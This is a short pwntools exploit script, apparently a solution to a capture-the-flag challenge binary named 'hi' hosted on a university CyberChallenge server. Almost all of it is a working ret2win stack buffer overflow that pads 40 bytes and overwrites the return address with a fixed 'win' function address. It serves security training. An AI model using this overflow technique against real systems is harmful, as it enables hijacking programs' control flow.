#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template hi
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'hi')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    if args.REMOTE:
        return remote("cyberchallenge.diag.uniroma1.it", 5027)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Partial RELRO
# Stack:      No canary found
# NX:         NX enabled
# PIE:        No PIE (0x400000)
# Stripped:   No

offset = 40
win = 0x00000000004006D7

payload = flat(
    b"A"*offset,
    win
)

io = start()

print(io.recvuntil(b"Enter your name: ").decode())

io.sendline(payload)

io.recvline()
print(io.recvline().decode())

io.close()

